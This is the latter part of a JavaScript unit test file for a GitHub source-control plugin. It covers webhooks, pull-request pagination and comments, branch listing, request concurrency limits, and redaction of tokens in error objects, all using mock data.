                    events: webhookConfig.actions,
                    name: 'web',
                    owner: 'dolores',
                    repo: 'violentdelights'
                });
            });
        });

        it('updates a pre-existing hook', () => {
            githubMock.repos.updateWebhook.resolves({ data: [] });

            return scm.addWebhook(webhookConfig).then(() => {
                assert.calledWith(githubMock.repos.listWebhooks, {
                    owner: 'dolores',
                    repo: 'violentdelights',
                    page: 1,
                    per_page: 30
                });
                assert.calledWith(githubMock.repos.updateWebhook, {
                    active: true,
                    config: {
                        content_type: 'json',
                        secret: 'somesecret',
                        url: 'https://somewhere.in/the/interwebs'
                    },
                    events: webhookConfig.actions,
                    hook_id: 783150,
                    name: 'web',
                    owner: 'dolores',
                    repo: 'violentdelights'
                });
            });
        });

        it('updates hook on a repo with a lot of other hooks', () => {
            const invalidHooks = [];

            for (let i = 0; i < 30; i += 1) {
                invalidHooks.push({});
            }

            githubMock.repos.listWebhooks.onCall(0).resolves({ data: invalidHooks });
            githubMock.repos.updateWebhook.resolves({ data: [] });

            return scm.addWebhook(webhookConfig).then(() => {
                assert.calledWith(githubMock.repos.listWebhooks, {
                    owner: 'dolores',
                    repo: 'violentdelights',
                    page: 2,
                    per_page: 30
                });
                assert.calledWith(githubMock.repos.updateWebhook, {
                    active: true,
                    config: {
                        content_type: 'json',
                        secret: 'somesecret',
                        url: 'https://somewhere.in/the/interwebs'
                    },
                    events: webhookConfig.actions,
                    hook_id: 783150,
                    name: 'web',
                    owner: 'dolores',
                    repo: 'violentdelights'
                });
            });
        });

        it('throws an error when failing to listWebhooks', () => {
            const testError = new Error('listWebhooksError');

            githubMock.repos.listWebhooks.rejects(testError);

            return scm.addWebhook(webhookConfig).then(assert.fail, err => {
                assert.equal(err, testError);
            });
        });

        it('throws an error when failing to createWebhook', () => {
            const testError = new Error('createWebhookError');

            githubMock.repos.listWebhooks.resolves({ data: [] });
            githubMock.repos.createWebhook.rejects(testError);

            return scm.addWebhook(webhookConfig).then(assert.fail, err => {
                assert.equal(err, testError);
            });
        });

        it('throws an error when failing to updateWebhook', () => {
            const testError = new Error('updateWebhookError');

            githubMock.repos.updateWebhook.rejects(testError);

            return scm.addWebhook(webhookConfig).then(assert.fail, err => {
                assert.equal(err, testError);
            });
        });
    });

    describe('GitHub request concurrency', () => {
        const command = token => ({
            action: 'get',
            scopeType: 'pulls',
            token,
            params: { owner: 'repoOwner', repo: 'repoName', pull_number: 1 }
        });
        let inFlight;
        let maxInFlight;

        beforeEach(() => {
            inFlight = 0;
            maxInFlight = 0;
            githubMock.pulls.get.callsFake(async () => {
                inFlight += 1;
                maxInFlight = Math.max(maxInFlight, inFlight);
                await new Promise(resolve => {
                    setImmediate(resolve);
                });
                inFlight -= 1;

                return { data: {}, status: 200 };
            });
        });

        it('sends at most 10 requests at once for one token by default', async () => {
            await Promise.all(Array.from({ length: 30 }, () => scm.breaker.runCommand(command('token'))));

            assert.equal(maxInFlight, 10);
            assert.callCount(githubMock.pulls.get, 30);
        });

        it('uses githubMaxConcurrency when configured', async () => {
            const limitedScm = new GithubScm({
                fusebox: { retry: { minTimeout: 1 } },
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                githubMaxConcurrency: 3
            });

            await Promise.all(Array.from({ length: 9 }, () => limitedScm.breaker.runCommand(command('token'))));

            assert.equal(maxInFlight, 3);
        });

        it('limits each token separately', async () => {
            const commands = Array.from({ length: 20 }, (_, i) => command(i % 2 ? 'tokenA' : 'tokenB'));

            await Promise.all(commands.map(c => scm.breaker.runCommand(c)));

            assert.equal(maxInFlight, 20);
        });

        it('applies to breakers created with a longer timeout', async () => {
            const breaker = scm._createBreakerWithTimeout(3);

            await Promise.all(Array.from({ length: 15 }, () => breaker.runCommand(command('token'))));

            assert.equal(maxInFlight, 10);
        });
    });

    describe('getOpenedPRs', () => {
        const scmUri = 'github.com:111:branchName';
        const config = {
            scmUri,
            token: 'token'
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'repoOwner/repoName'
                }
            });
        });

        it('returns a list of opened pull requests', () => {
            githubMock.pulls.list.resolves({
                data: [
                    {
                        number: 1,
                        title: 'Test 1',
                        user: {
                            login: 'collab1',
                            html_url: '/collab1'
                        },
                        created_at: '2018-10-09T21:35:31Z',
                        html_url: '/pull/1'
                    },
                    {
                        number: 2,
                        title: 'Test 2',
                        user: {
                            login: 'collab2',
                            html_url: '/collab2'
                        },
                        created_at: '2018-10-10T21:35:31Z',
                        html_url: '/pull/2'
                    }
                ]
            });

            return scm._getOpenedPRs(config).then(data => {
                assert.deepEqual(data, [
                    {
                        name: 'PR-1',
                        ref: 'pull/1/merge',
                        title: 'Test 1',
                        username: 'collab1',
                        createTime: '2018-10-09T21:35:31Z',
                        userProfile: '/collab1',
                        url: '/pull/1'
                    },
                    {
                        name: 'PR-2',
                        ref: 'pull/2/merge',
                        title: 'Test 2',
                        username: 'collab2',
                        createTime: '2018-10-10T21:35:31Z',
                        userProfile: '/collab2',
                        url: '/pull/2'
                    }
                ]);

                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledWith(githubMock.pulls.list, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    state: 'open',
                    per_page: 100,
                    page: 1
                });
            });
        });

        it('returns a list of opened pull requests when scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/repoOwner/repoName/tree/branch',
                name: 'repoOwner/repoName'
            };

            githubMock.pulls.list.resolves({
                data: [
                    {
                        number: 1,
                        title: 'Test 1',
                        user: {
                            login: 'collab1',
                            html_url: '/collab1'
                        },
                        created_at: '2018-10-09T21:35:31Z',
                        html_url: '/pull/1'
                    },
                    {
                        number: 2,
                        title: 'Test 2',
                        user: {
                            login: 'collab2',
                            html_url: '/collab2'
                        },
                        created_at: '2018-10-10T21:35:31Z',
                        html_url: '/pull/2'
                    }
                ]
            });

            return scm._getOpenedPRs(configWithScmRepo).then(data => {
                assert.deepEqual(data, [
                    {
                        name: 'PR-1',
                        ref: 'pull/1/merge',
                        title: 'Test 1',
                        username: 'collab1',
                        createTime: '2018-10-09T21:35:31Z',
                        userProfile: '/collab1',
                        url: '/pull/1'
                    },
                    {
                        name: 'PR-2',
                        ref: 'pull/2/merge',
                        title: 'Test 2',
                        username: 'collab2',
                        createTime: '2018-10-10T21:35:31Z',
                        userProfile: '/collab2',
                        url: '/pull/2'
                    }
                ]);

                assert.notCalled(githubMock.request);
                assert.calledWith(githubMock.pulls.list, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    state: 'open',
                    per_page: 100,
                    page: 1
                });
            });
        });

        const makePullRequests = (start, count) =>
            Array.from({ length: count }, (_, i) => ({
                number: start + i,
                title: `Test ${start + i}`,
                user: {
                    login: 'collab',
                    html_url: '/collab'
                },
                created_at: '2018-10-09T21:35:31Z',
                html_url: `/pull/${start + i}`
            }));

        it('returns opened pull requests from every page', () => {
            githubMock.pulls.list.onCall(0).resolves({ data: makePullRequests(1, 100) });
            githubMock.pulls.list.onCall(1).resolves({ data: makePullRequests(101, 100) });
            githubMock.pulls.list.onCall(2).resolves({ data: makePullRequests(201, 32) });

            return scm._getOpenedPRs(config).then(data => {
                assert.lengthOf(data, 232);
                assert.equal(data[100].name, 'PR-101');
                assert.equal(data[231].name, 'PR-232');
                assert.callCount(githubMock.pulls.list, 3);
                [1, 2, 3].forEach((page, i) => {
                    assert.calledWith(githubMock.pulls.list.getCall(i), {
                        owner: 'repoOwner',
                        repo: 'repoName',
                        state: 'open',
                        per_page: 100,
                        page
                    });
                });
                assert.notCalled(winstonMock.warn);
            });
        });

        it('stops after an empty page when the count is a multiple of the page size', () => {
            githubMock.pulls.list.onCall(0).resolves({ data: makePullRequests(1, 100) });
            githubMock.pulls.list.onCall(1).resolves({ data: [] });

            return scm._getOpenedPRs(config).then(data => {
                assert.lengthOf(data, 100);
                assert.callCount(githubMock.pulls.list, 2);
            });
        });

        it('stops at the page cap and logs a warning', () => {
            githubMock.pulls.list.callsFake(({ page }) =>
                Promise.resolve({ data: makePullRequests((page - 1) * 100 + 1, 100) })
            );

            return scm._getOpenedPRs(config).then(data => {
                assert.lengthOf(data, 5000);
                assert.callCount(githubMock.pulls.list, 50);
                assert.calledOnce(winstonMock.warn);
                assert.match(winstonMock.warn.firstCall.args[0], /repoOwner\/repoName has at least 5000/);
            });
        });

        it('rejects when a later page fails', () => {
            const testError = new Error('testError');

            githubMock.pulls.list.onCall(0).resolves({ data: makePullRequests(1, 100) });
            githubMock.pulls.list.onCall(1).rejects(testError);

            return scm._getOpenedPRs(config).then(assert.fail, err => {
                assert.strictEqual(err.message, testError.message);
                assert.callCount(githubMock.pulls.list, 2);
            });
        });

        it('rejects when failing to lookup the SCM URI information', () => {
            const testError = new Error('testError');

            githubMock.request.rejects(testError);

            return scm._getOpenedPRs(config).then(assert.fail, err => {
                assert.instanceOf(err, Error);
                assert.strictEqual(testError.message, err.message);
            });
        });

        it('rejects when failing to fetch opened pull requests', () => {
            const testError = new Error('testError');

            githubMock.pulls.list.rejects(testError);

            return scm._getOpenedPRs(config).then(assert.fail, err => {
                assert.instanceOf(err, Error);
                assert.strictEqual(testError.message, err.message);
            });
        });
    });

    describe('_getPrInfo', () => {
        const scmUri = 'github.com:111:branchName';
        const config = {
            scmUri,
            token: 'token',
            prNum: 1
        };
        const sha = '6dcb09b5b57875f334f61aebed695e2e4193db5e';

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'repoOwner/repoName'
                }
            });
        });

        it('returns a pull request with the given prNum', () => {
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm._getPrInfo(config).then(data => {
                assert.deepEqual(data, {
                    name: 'PR-1',
                    ref: 'pull/1/merge',
                    sha,
                    url: 'https://github.com/octocat/Hello-World/pull/1',
                    username: 'octocat',
                    title: 'new-feature',
                    createTime: '2011-01-26T19:01:12Z',
                    userProfile: 'https://github.com/octocat',
                    prBranchName: 'new-topic',
                    baseBranch: 'master',
                    mergeable: true,
                    prSource: 'branch'
                });
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledWith(githubMock.pulls.get, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    pull_number: 1
                });
            });
        });

        it('returns a pull request with the given prNum and scmRepo', () => {
            const configWithScmRepo = { ...config };

            githubMock.pulls.get.resolves({ data: testPrGet });
            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/repoOwner/repoName/tree/branch',
                name: 'repoOwner/repoName'
            };

            return scm._getPrInfo(configWithScmRepo).then(data => {
                assert.deepEqual(data, {
                    name: 'PR-1',
                    ref: 'pull/1/merge',
                    sha,
                    url: 'https://github.com/octocat/Hello-World/pull/1',
                    username: 'octocat',
                    title: 'new-feature',
                    createTime: '2011-01-26T19:01:12Z',
                    userProfile: 'https://github.com/octocat',
                    prBranchName: 'new-topic',
                    baseBranch: 'master',
                    mergeable: true,
                    prSource: 'branch'
                });
                assert.notCalled(githubMock.request);
                assert.calledWith(githubMock.pulls.get, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    pull_number: 1
                });
            });
        });

        it('returns a pull request for no fork repo', () => {
            githubMock.pulls.get.resolves({ data: testPrGetNoForkRepo });

            return scm._getPrInfo(config).then(data => {
                assert.deepEqual(data, {
                    name: 'PR-1',
                    ref: 'pull/1/merge',
                    sha,
                    url: 'https://github.com/octocat/Hello-World/pull/1',
                    username: 'octocat',
                    title: 'new-feature',
                    createTime: '2011-01-26T19:01:12Z',
                    userProfile: 'https://github.com/octocat',
                    prBranchName: 'new-topic',
                    baseBranch: 'master',
                    mergeable: null,
                    prSource: 'fork'
                });
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledWith(githubMock.pulls.get, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    pull_number: 1
                });
            });
        });

        it('rejects when failing to lookup the SCM URI information', () => {
            const testError = new Error('testError');

            githubMock.request.rejects(testError);

            return scm._getPrInfo(config).then(assert.fail, err => {
                assert.instanceOf(err, Error);
                assert.strictEqual(testError.message, err.message);
            });
        });

        it('rejects when failing to get the pull request', () => {
            const testError = new Error('testError');

            githubMock.pulls.get.rejects(testError);

            return scm._getPrInfo(config).then(assert.fail, err => {
                assert.instanceOf(err, Error);
                assert.strictEqual(testError.message, err.message);
            });
        });

        it('reuses request-local cache entries when mergeable is resolved', async () => {
            const requestCache = new Map();

            githubMock.pulls.get.resolves({ data: testPrGet });

            const first = await scm.withRequestCache(requestCache, () => scm._getPrInfo(config));
            const second = await scm.withRequestCache(requestCache, () => scm._getPrInfo(config));

            assert.deepEqual(first, second);
            assert.calledOnce(githubMock.request);
            assert.calledOnce(githubMock.pulls.get);
        });

        it('does not cache unresolved mergeability responses', async () => {
            const requestCache = new Map();

            githubMock.pulls.get.resolves({ data: testPrGetNullMergeable });

            await scm.withRequestCache(requestCache, () => scm._getPrInfo(config));
            await scm.withRequestCache(requestCache, () => scm._getPrInfo(config));

            assert.calledTwice(githubMock.pulls.get);
        });
    });

    describe('_addPrComment', () => {
        const scmUri = 'github.com:111:branchName';
        const comments = [{ text: 'this was a great PR' }];
        const jobName = 'PR-1:main';
        const pipelineId = '123456';
        const config = {
            scmUri,
            token: 'token',
            prNum: 1,
            jobName,
            pipelineId,
            comments
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'repoOwner/repoName'
                }
            });
        });

        it('returns some metadata about the comment', () => {
            githubMock.issues.createComment.resolves({ data: testPrCreateComment });

            return scm._addPrComment(config).then(data => {
                assert.deepEqual(data, [
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    }
                ]);
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledWith(githubMock.issues.createComment, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    issue_number: 1,
                    body: comments[0].text
                });
            });
        });

        it('returns some metadata about the comment when scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/repoOwner/repoName/tree/branch',
                name: 'repoOwner/repoName'
            };

            githubMock.issues.createComment.resolves({ data: testPrCreateComment });

            return scm._addPrComment(configWithScmRepo).then(data => {
                assert.deepEqual(data, [
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    }
                ]);
                assert.notCalled(githubMock.request);
                assert.calledWith(githubMock.issues.createComment, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    issue_number: 1,
                    body: comments[0].text
                });
            });
        });

        it('creates multiple comments', () => {
            const multipleComments = [
                { text: 'this was a great PR', keyWord: 'foo' },
                { text: 'this was not a great PR', keyWord: 'bar' }
            ];
            const configWithMultiComment = {
                scmUri,
                token: 'token',
                prNum: 1,
                jobName,
                pipelineId,
                comments: multipleComments
            };

            githubMock.issues.createComment.resolves({ data: testPrCreateComment });

            return scm._addPrComment(configWithMultiComment).then(data => {
                assert.deepEqual(data, [
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    },
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    }
                ]);
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledTwice(githubMock.issues.createComment);
                assert.calledWith(githubMock.issues.createComment.firstCall, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    issue_number: 1,
                    body: multipleComments[0].text
                });
                assert.calledWith(githubMock.issues.createComment.secondCall, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    issue_number: 1,
                    body: multipleComments[1].text
                });
            });
        });

        it('edits multiple comments', () => {
            const multipleComments = [
                { text: 'this was a great PR', keyWord: 'foo' },
                { text: 'this was not a great PR', keyWord: 'bar' }
            ];
            const configWithMultiComment = {
                scmUri,
                token: 'token',
                prNum: 1,
                jobName,
                pipelineId,
                comments: multipleComments
            };

            githubMock.issues.updateComment.resolves({ data: testPrCreateComment });
            githubMock.issues.listComments.resolves({ data: testPrListComment });

            return scm._addPrComment(configWithMultiComment).then(data => {
                assert.deepEqual(data, [
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    },
                    {
                        commentId: '1',
                        createTime: '2011-04-14T16:00:49Z',
                        username: 'octocat'
                    }
                ]);
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '111' });
                assert.calledTwice(githubMock.issues.updateComment);
                assert.calledWithMatch(githubMock.issues.updateComment, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    comment_id: 1,
                    body: multipleComments[0].text
                });
                assert.calledWithMatch(githubMock.issues.updateComment, {
                    owner: 'repoOwner',
                    repo: 'repoName',
                    comment_id: 1,
                    body: multipleComments[1].text
                });
                assert.notCalled(githubMock.issues.createComment);
            });
        });

        it('rejects when failing to lookup the SCM URI information', () => {
            const testError = new Error('testError');

            githubMock.request.rejects(testError);

            return scm._addPrComment(config).then(assert.fail, err => {
                assert.instanceOf(err, Error);
                assert.strictEqual(testError.message, err.message);
            });
        });

        it('returns null when failing to add the pull request comment', () => {
            const testError = new Error('testError');

            githubMock.issues.createComment.rejects(testError);

            return scm
                ._addPrComment(config)
                .then(data => {
                    assert.isEmpty(data);
                })
                .catch(err => {
                    assert.deepEqual(err, testError);
                    assert.calledWith(githubMock.issues.createComment, config);
                });
        });
    });

    describe('getScmContexts', () => {
        it('returns a default scmContext', () => {
            const result = scm.getScmContexts();

            return assert.deepEqual(result, ['github:github.com']);
        });

        it('returns a scmContext for github enterprise', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret'
            });

            const result = scm.getScmContexts();

            return assert.deepEqual(result, ['github:github.screwdriver.cd']);
        });

        it('returns a scmContext for github enterprise cloud', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheCloud: true,
                gheCloudSlug: 'ghe-slug',
                gheCloudCookie: 'github-example-github.com',
                gheCloudContext: 'github:example.github.com',
                secret: 'somesecret'
            });

            const result = scm.getScmContexts();

            return assert.deepEqual(result, ['github:example.github.com']);
        });
    });

    describe('canHandleWebhook', () => {
        let testHeaders;

        beforeEach(() => {
            testHeaders = {
                'x-hub-signature': 'sha1=28b327e936e52b6ffb6014d3e1d7372a74d82992',
                'x-github-event': 'pull_request',
                'x-github-delivery': '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29'
            };
        });

        it('returns true for a pull request event payload', () => {
            testHeaders['x-hub-signature'] = 'sha1=41d0508ffed278fde2fd5a84fd75c109a7039f90';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadOpen)).then(result => {
                assert.strictEqual(result, true);
            });
        });

        it('returns true for a pull request being closed', () => {
            testHeaders['x-hub-signature'] = 'sha1=2d51c3a4eaab65832c119ec3db951de54ec38736';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadClose)).then(result => {
                assert.strictEqual(result, true);
            });
        });

        it('returns true for a pull request being synchronized', () => {
            testHeaders['x-hub-signature'] = 'sha1=583afb7551c9bc412f7496bc840b027931e97846';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadSync)).then(result => {
                assert.strictEqual(result, true);
            });
        });

        it('returns true for a push event payload', () => {
            testHeaders['x-github-event'] = 'push';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadPush)).then(result => {
                assert.strictEqual(result, true);
            });
        });

        it('returns false when signature is not valid', () => {
            testHeaders['x-hub-signature'] = 'sha1=25cebb8fff2c10ec8d0712e3ab0163218d375492';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadPing)).then(result => {
                assert.strictEqual(result, false);
            });
        });

        it('returns true when the github event is not valid', () => {
            testHeaders['x-github-event'] = 'REEEEEEEE';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadPush)).then(result => {
                assert.strictEqual(result, true);
            });
        });

        it('returns false when different github payload', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret'
            });

            testHeaders['x-hub-signature'] = 'sha1=41d0508ffed278fde2fd5a84fd75c109a7039f90';

            return scm.canHandleWebhook(testHeaders, JSON.stringify(testPayloadOpen)).then(result => {
                assert.strictEqual(result, false);
            });
        });
    });

    describe('getBranchList', () => {
        const branchListConfig = {
            scmUri: 'github.com:1289:branchName',
            token: 'fakeToken'
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'dolores/violentdelights'
                }
            });
            githubMock.repos.listBranches.resolves({
                data: [
                    {
                        name: 'master',
                        commit: {
                            sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                            url: 'https://api.github.com/repos/octocat/Hello-World/commits/c5b97'
                        },
                        protected: true,
                        protection_url: 'https://api.github.com/protect'
                    }
                ]
            });
        });

        it('gets branches', done => {
            scm.getBranchList(branchListConfig)
                .then(b => {
                    assert.calledWith(githubMock.repos.listBranches, {
                        owner: 'dolores',
                        repo: 'violentdelights',
                        page: 1,
                        per_page: 100
                    });
                    assert.deepEqual(b, [{ name: 'master' }]);
                    done();
                })
                .catch(done);
        });

        it('gets branches when scmRepo is passed', done => {
            const configWithScmRepo = { ...branchListConfig };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/dolores/violentdelights/tree/branch',
                name: 'dolores/violentdelights'
            };

            scm.getBranchList(configWithScmRepo)
                .then(b => {
                    assert.calledWith(githubMock.repos.listBranches, {
                        owner: 'dolores',
                        repo: 'violentdelights',
                        page: 1,
                        per_page: 100
                    });
                    assert.deepEqual(b, [{ name: 'master' }]);
                    assert.notCalled(githubMock.request);
                    done();
                })
                .catch(done);
        });

        it('gets a lot of branches', done => {
            const fakeBranches = [];

            for (let i = 0; i < 300; i += 1) {
                const bInfo = {
                    name: `master${i}`,
                    commit: {
                        sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                        url: 'https://api.github.com/repos/octocat/Hello-World/commits/c5b97'
                    },
                    protected: true,
                    protection_url: 'https://api.github.com/protect'
                };

                fakeBranches.push(bInfo);
            }
            /* eslint-disable */
            githubMock.repos.listBranches.onCall(0).resolves({ data: fakeBranches.slice(0, 100) });
            githubMock.repos.listBranches.onCall(1).resolves({ data: fakeBranches.slice(100, 200) });
            githubMock.repos.listBranches.onCall(2).resolves({ data: fakeBranches.slice(200, 300) });
            githubMock.repos.listBranches.onCall(3).resolves({ data: [] });
            scm.getBranchList(branchListConfig).then((branches) => {
                assert.equal(branches.length, 300);
                done();
            }).catch(done);
        });

        it('throws an error when failing to listBranches', () => {
            const testError = new Error('listBranchesError');

            githubMock.repos.listBranches.rejects(testError);

            return scm.getBranchList(branchListConfig).then(assert.fail, (err) => {
                assert.equal(err, testError);
            });
        });
    });

    describe('openPr', () => {
        const openPrConfig = {
            checkoutUrl: 'git@github.com:screwdriver-cd/scm-github.git#master',
            token: 'thisisatoken',
            files: [{
                name: 'file.txt',
                content: 'content'
            }],
            title: 'update file',
            message: 'update file'
        };

        beforeEach(() => {
            githubMock.repos.getBranch.resolves({
                data: {
                    name: 'master',
                    commit: {
                        sha: '1234',
                    }
                }
            });
            githubMock.git.createRef.resolves({
                data: {
                    ref: 'refs/heads/update_file'
                }
            });
            githubMock.repos.createOrUpdateFileContents.resolves({
                data: {
                    content: {
                        name: 'file.txt',
                        path: 'file.txt'
                    }
                }
            });
            githubMock.pulls.create.resolves({
                data: {
                    url: 'https://api.github.com/repos/screwdriver-cd/scm-github/pulls/1347',
                    id: 1
                }
            });
        });

        it('opens pull request', (done) => {
            scm.openPr(openPrConfig).then((pr) => {
                assert.calledWith(githubMock.repos.getBranch, {
                    owner: 'screwdriver-cd',
                    repo: 'scm-github',
                    branch: 'master'
                });
                assert.calledWith(githubMock.git.createRef, {
                    owner: 'screwdriver-cd',
                    repo: 'scm-github',
                    ref: 'refs/heads/update_file',
                    sha: '1234'
                });
                assert.calledWith(githubMock.repos.createOrUpdateFileContents, {
                    owner: 'screwdriver-cd',
                    repo: 'scm-github',
                    path: 'file.txt',
                    branch: 'update_file',
                    message: 'update file',
                    content: Buffer.from('content').toString('base64')
                });
                assert.calledWith(githubMock.pulls.create, {
                    owner: 'screwdriver-cd',
                    repo: 'scm-github',
                    title: 'update file',
                    head: 'screwdriver-cd:update_file',
                    base: 'master'
                });
                assert.deepEqual(
                    pr.data,
                    {
                        url: 'https://api.github.com/repos/screwdriver-cd/scm-github/pulls/1347',
                        id: 1
                    }
                );
                done();
            });
        });

        it('opens pull request with multiple file updates', (done) => {
            const openPrConfig = {
                checkoutUrl: 'git@github.com:screwdriver-cd/scm-github.git#master',
                token: 'thisisatoken',
                files: [{
                    name: 'file.txt',
                    content: 'content'
                }, {
                    name: 'file2.txt',
                    content: 'content'
                }],
                title: 'update file',
                message: 'update file'
            };

            scm.openPr(openPrConfig).then((pr) => {
                assert.deepEqual(
                    pr.data,
                    {
                        url: 'https://api.github.com/repos/screwdriver-cd/scm-github/pulls/1347',
                        id: 1
                    }
                )
            });

            done();
        });

        it('throws an error when failing to get branch', () => {
            const testError = new Error('getBranchError');

            githubMock.repos.getBranch.rejects(testError);

            return scm.openPr(openPrConfig).then(assert.fail, (err) => {
                assert.equal(err, testError);
            });
        });

        it('throws an error when failing to create Ref', () => {
            const testError = new Error('createRefError');

            githubMock.git.createRef.rejects(testError);

            return scm.openPr(openPrConfig).then(assert.fail, (err) => {
                assert.equal(err, testError);
            });
        });

        it('throws an error when failing to create file', () => {
            const testError = new Error('createFileError');

            githubMock.repos.createOrUpdateFileContents.rejects(testError);

            return scm.openPr(openPrConfig).then(assert.fail, (err) => {
                assert.equal(err, testError);
            });
        });

        it('throws an error when failing to open pull request', () => {
            const testError = new Error('pullsCreateError');

            githubMock.pulls.create.rejects(testError);

            return scm.openPr(openPrConfig).then(assert.fail, (err) => {
                assert.equal(err, testError);
            });
        });
    });

    describe('_isEnterpriseUser', () => {
        const login = 'ai_humanoid';
        const slug = 'EAU';
        const id = 'EAU_1234567';
        const token = 'a_secret_token';
        let config;

        beforeEach(() => {
            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: 'github.com',
                gheCloud: true,
                gheCloudSlug: slug

            });

            sinon.stub(scm.scmGithubGQL, 'getEnterpriseUserAccount').resolves();
        });

        it('returns true if user is an enterprise user', async () => {
            config = {
                login,
                token
            };

            scm.scmGithubGQL.getEnterpriseUserAccount.resolves({
                type: 'EnterpriseUserAccount',
                login,
                id
            })

            const result = await scm._isEnterpriseUser(config);

            assert.strictEqual(result, true);
            assert.calledWith(scm.scmGithubGQL.getEnterpriseUserAccount, {
                ...config,
                slug
            });
        })

        it('returns false if user is not an enterprise user', async () => {
            scm.scmGithubGQL.getEnterpriseUserAccount.resolves(null);
            config.login = 'not_an_enterprise_user';

            const result = await scm._isEnterpriseUser(config);

            assert.strictEqual(result, false);
            assert.calledWith(scm.scmGithubGQL.getEnterpriseUserAccount, {
                ...config,
                slug
            });
        });
    });
});

describe('sanitizeError', () => {
    const { sanitizeError } = require('../index.js');

    it('redacts authorization-bearing fields at top level', () => {
        const err = new Error('boom');
        err.token = 'ghp_topsecret';
        err.headers = { Authorization: 'token ghp_topsecret', 'content-type': 'application/json' };

        const out = sanitizeError(err);
        assert.equal(out.token, '[REDACTED]');
        assert.equal(out.headers.Authorization, '[REDACTED]');
        assert.equal(out.headers['content-type'], 'application/json');
    });

    it('redacts at arbitrary depth in Octokit-shaped errors', () => {
        const err = {
            message: 'Request failed',
            request: { headers: { authorization: 'token ghp_x' }, url: 'https://api.github.com/foo' },
            response: { status: 500, headers: { 'x-ratelimit-remaining': '0' } }
        };

        const out = sanitizeError(err);
        assert.equal(out.request.headers.authorization, '[REDACTED]');
        assert.equal(out.request.url, 'https://api.github.com/foo');
        assert.equal(out.response.status, 500);
    });

    it('handles circular references without throwing', () => {
        const err = { name: 'CircularErr' };
        err.self = err;
        const out = sanitizeError(err);
        assert.equal(out.name, 'CircularErr');
        assert.equal(out.self, '[Circular]');
    });

    it('returns primitives unchanged', () => {
        assert.equal(sanitizeError(null), null);
        assert.equal(sanitizeError('plain'), 'plain');
        assert.equal(sanitizeError(42), 42);
    });
});
